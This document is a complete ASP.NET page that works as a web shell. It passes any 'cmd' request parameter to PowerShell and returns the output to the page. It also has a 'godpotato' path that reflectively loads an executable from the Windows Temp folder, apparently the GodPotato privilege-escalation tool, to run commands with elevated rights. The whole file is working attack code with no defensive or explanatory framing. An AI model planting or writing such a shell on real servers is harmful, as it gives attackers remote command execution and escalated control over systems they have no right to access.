<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void RunGodPotato(string cmd) {
    string script = "$a=[Reflection.Assembly]::Load([IO.File]::ReadAllBytes('C:\\Windows\\Temp\\gp4.exe'));$a.EntryPoint.Invoke($null,@(,[string[]]@('-cmd','" + cmd + "')))";
    var psi = new ProcessStartInfo("powershell.exe", "-NoProfile -Command \"" + script + "\"");
    psi.UseShellExecute = false;
    psi.RedirectStandardOutput = true;
    var p = Process.Start(psi);
    Response.Write(p.StandardOutput.ReadToEnd());
}
protected void Page_Load(object sender, EventArgs e) {
    string cmd = Request["cmd"];
    if (cmd == "godpotato") { RunGodPotato("whoami"); return; }
    var psi = new ProcessStartInfo("powershell.exe", "-NoProfile -Command \"" + Request["cmd"] + "\"");
    psi.UseShellExecute = false;
    psi.RedirectStandardOutput = true;
    var p = Process.Start(psi);
    Response.Write(p.StandardOutput.ReadToEnd());
}
</script>
